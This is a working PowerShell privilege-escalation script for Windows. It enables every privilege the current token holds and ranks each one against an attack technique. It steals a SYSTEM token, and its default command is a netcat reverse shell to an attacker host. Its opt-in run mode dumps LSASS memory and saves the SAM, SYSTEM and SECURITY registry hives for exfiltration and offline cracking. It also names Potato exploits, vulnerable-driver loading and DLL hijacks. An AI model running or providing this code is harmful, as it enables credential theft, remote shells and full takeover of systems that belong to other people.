param(
    [switch]$Run,
    [switch]$StealToken,
    [int]$SourcePid = 0,
    [string]$Cmd = 'C:\Windows\Temp\nc.exe <ATTACKER_IP> <PORT> -e cmd.exe',
    [string]$PrivText
)

# ── Token theft (SeDebug to open a SYSTEM proc + SeImpersonate to spawn) ──────
# Same chain as PowerSploit Invoke-TokenManipulation / Incognito / meterpreter
# steal_token: OpenProcess -> OpenProcessToken -> DuplicateTokenEx -> CreateProcessWithTokenW.
function Invoke-StealSystemToken {
    param([int]$Pid, [string]$Command)
    Add-Type -Namespace Win -Name Tok -MemberDefinition @'
[DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("advapi32.dll", SetLastError=true)] public static extern bool OpenProcessToken(IntPtr h, uint a, out IntPtr t);
[DllImport("advapi32.dll", SetLastError=true)] public static extern bool DuplicateTokenEx(IntPtr t, uint a, IntPtr sa, int imp, int type, out IntPtr dup);
[DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)] public static extern bool CreateProcessWithTokenW(IntPtr t, int lf, string app, string cmd, int cf, IntPtr env, string dir, ref STARTUPINFO si, out PROCESS_INFORMATION pi);
[StructLayout(LayoutKind.Sequential, CharSet=CharSet.Unicode)] public struct STARTUPINFO { public int cb; public string a,b,c; public int d,e,f,g,h,i,j,k; public short l,m; public IntPtr n,o,p,q; }
[StructLayout(LayoutKind.Sequential)] public struct PROCESS_INFORMATION { public IntPtr p,t; public int pid,tid; }
'@ | Out-Null
    if ($Pid -eq 0) { $Pid = (Get-Process winlogon -ErrorAction SilentlyContinue | Select-Object -First 1 -Expand Id) }
    if (-not $Pid) { Write-Host "[-] no SYSTEM source process (winlogon) found" -ForegroundColor Red; return }
    $hProc = [Win.Tok]::OpenProcess(0x0400, $false, $Pid)                       # PROCESS_QUERY_INFORMATION
    if ($hProc -eq [IntPtr]::Zero) { Write-Host "[-] OpenProcess($Pid) failed — SeDebug needed to open a SYSTEM process" -ForegroundColor Red; return }
    $hTok = [IntPtr]::Zero
    if (-not [Win.Tok]::OpenProcessToken($hProc, 0x0002 -bor 0x0008 -bor 0x0001, [ref]$hTok)) { Write-Host "[-] OpenProcessToken failed" -ForegroundColor Red; return }
    $dup = [IntPtr]::Zero
    if (-not [Win.Tok]::DuplicateTokenEx($hTok, 0xF01FF, [IntPtr]::Zero, 2, 1, [ref]$dup)) { Write-Host "[-] DuplicateTokenEx failed" -ForegroundColor Red; return }
    $si = New-Object Win.Tok+STARTUPINFO; $si.cb = [Runtime.InteropServices.Marshal]::SizeOf($si)
    $pi = New-Object Win.Tok+PROCESS_INFORMATION
    if ([Win.Tok]::CreateProcessWithTokenW($dup, 0, $null, "cmd.exe /c $Command", 0, [IntPtr]::Zero, $null, [ref]$si, [ref]$pi)) {
        Write-Host "[+] Spawned as SYSTEM (pid $($pi.pid)) running: $Command" -ForegroundColor Green
    } else {
        Write-Host "[-] CreateProcessWithTokenW failed — needs SeImpersonate; if you only have SeDebug use CreateProcessAsUser, if only SeImpersonate use Potato/PrintSpoofer" -ForegroundColor Yellow
    }
}

# ── 1. Enable every privilege the token already holds ────────────────────────
# RtlAdjustPrivilege flips a held privilege to Enabled; it CANNOT grant one that
# isn't in the token, so looping every ID just enables all available privileges.
if (-not $PrivText) {
    Add-Type -MemberDefinition @'
[DllImport("ntdll.dll")]
public static extern int RtlAdjustPrivilege(int Privilege, bool Enable, bool CurrentThread, out bool Enabled);
'@ -Name Priv -Namespace NT | Out-Null
    0..40 | ForEach-Object { $e = $false; [void][NT.Priv]::RtlAdjustPrivilege($_, $true, $false, [ref]$e) }
    Write-Host "[*] Enabled all held privileges. Current token:`n" -ForegroundColor Green
    $PrivText = (whoami /priv | Out-String)
    Write-Host $PrivText
}

# ── 2. Map present privileges -> attack ──────────────────────────────────────
function Has($p) { $PrivText -match $p }
$plan = New-Object System.Collections.Generic.List[object]
function Add-Plan($priv, $native, $action) { $plan.Add([pscustomobject]@{ Priv = $priv; Native = $native; Action = $action }) }

if (Has 'SeImpersonatePrivilege')        { Add-Plan 'SeImpersonate'      $false "GodPotato-NET4.exe -cmd `"$Cmd`"   (or PrintSpoofer64 -i -c cmd / JuicyPotatoNG / SweetPotato)" }
if (Has 'SeAssignPrimaryTokenPrivilege') { Add-Plan 'SeAssignPrimary'    $false "PrintSpoofer64.exe -i -c powershell   (needs Spooler; FullPowers.exe first if service privs were stripped)" }
if (Has 'SeDebugPrivilege')              { Add-Plan 'SeDebug'            $true  "LSASS dump (native LOLBin, 🔴 heavily signatured): rundll32 comsvcs.dll MiniDump <lsass_pid> C:\Windows\Temp\l.dmp full" }
if (Has 'SeBackupPrivilege')             { Add-Plan 'SeBackup'           $true  "reg save of SAM/SYSTEM/SECURITY -> impacket-secretsdump -sam -system -security LOCAL   (or diskshadow/robocopy for ntds.dit)" }
if (Has 'SeRestorePrivilege')            { Add-Plan 'SeRestore'          $true  "Overwrite a SYSTEM-launched binary (Utilman.exe / sethc.exe) or a service ImagePath, then trigger it" }
if (Has 'SeTakeOwnershipPrivilege')      { Add-Plan 'SeTakeOwnership'    $true  "takeown /f <protected> && icacls <protected> /grant `$env:USERNAME`:F -> read SAM/registry hives" }
if (Has 'SeLoadDriverPrivilege')         { Add-Plan 'SeLoadDriver'       $false "NtLoadDriver + HKCU ImagePath -> load a vulnerable driver (Capcom.sys / RTCore64) -> kernel code exec" }
if (Has 'SeManageVolumePrivilege')       { Add-Plan 'SeManageVolume'     $false "SeManageVolumeExploit.exe -> full write to C:\Windows\System32 -> DLL hijack (tzres.dll / WptsExtensions.dll)" }
if (Has 'SeTcbPrivilege')                { Add-Plan 'SeTcb'              $false "LogonUser/S4U to mint a token with elevated group membership (TcbElevation PoC)" }
if (Has 'SeCreateTokenPrivilege')        { Add-Plan 'SeCreateToken'      $false "Forge an Administrators token via NtCreateToken (rare; instant SYSTEM)" }
if (Has 'SeRelabelPrivilege')            { Add-Plan 'SeRelabel'          $false "Lower the mandatory integrity label on a protected object; chain with a kernel write primitive" }

if ($plan.Count -eq 0) {
    Write-Host "`n[!] No high-value token privileges present. Pivot: unquoted services / weak service ACLs / AlwaysInstallElevated / autologon creds / AD ACLs." -ForegroundColor Yellow
    return
}
Write-Host "`n[+] Exploitable privileges detected (ranked, native = no external binary needed):`n" -ForegroundColor Green
$plan | Sort-Object -Property Native -Descending | Format-Table -AutoSize -Wrap

if ($StealToken -and ((Has 'SeDebugPrivilege') -or (Has 'SeImpersonatePrivilege'))) {
    Write-Host "[*] SeDebug/SeImpersonate present -> attempting pure-PS SYSTEM token theft ..." -ForegroundColor Cyan
    Invoke-StealSystemToken -Pid $SourcePid -Command $Cmd
}

# ── 3. Auto-run the fully-native techniques (opt-in) ─────────────────────────
if ($Run) {
    $tmp = 'C:\Windows\Temp'
    foreach ($p in ($plan | Where-Object Native)) {
        Write-Host "[*] Executing native technique for $($p.Priv) ..." -ForegroundColor Cyan
        switch ($p.Priv) {
            'SeDebug'  { $lp = (Get-Process lsass).Id; & rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $lp "$tmp\l.dmp" full }
            'SeBackup' { reg save hklm\sam "$tmp\sam.sav" /y; reg save hklm\system "$tmp\system.sav" /y; reg save hklm\security "$tmp\security.sav" /y }
        }
    }
    Write-Host "[+] Native loot written to $tmp — exfil and run secretsdump offline." -ForegroundColor Green
}
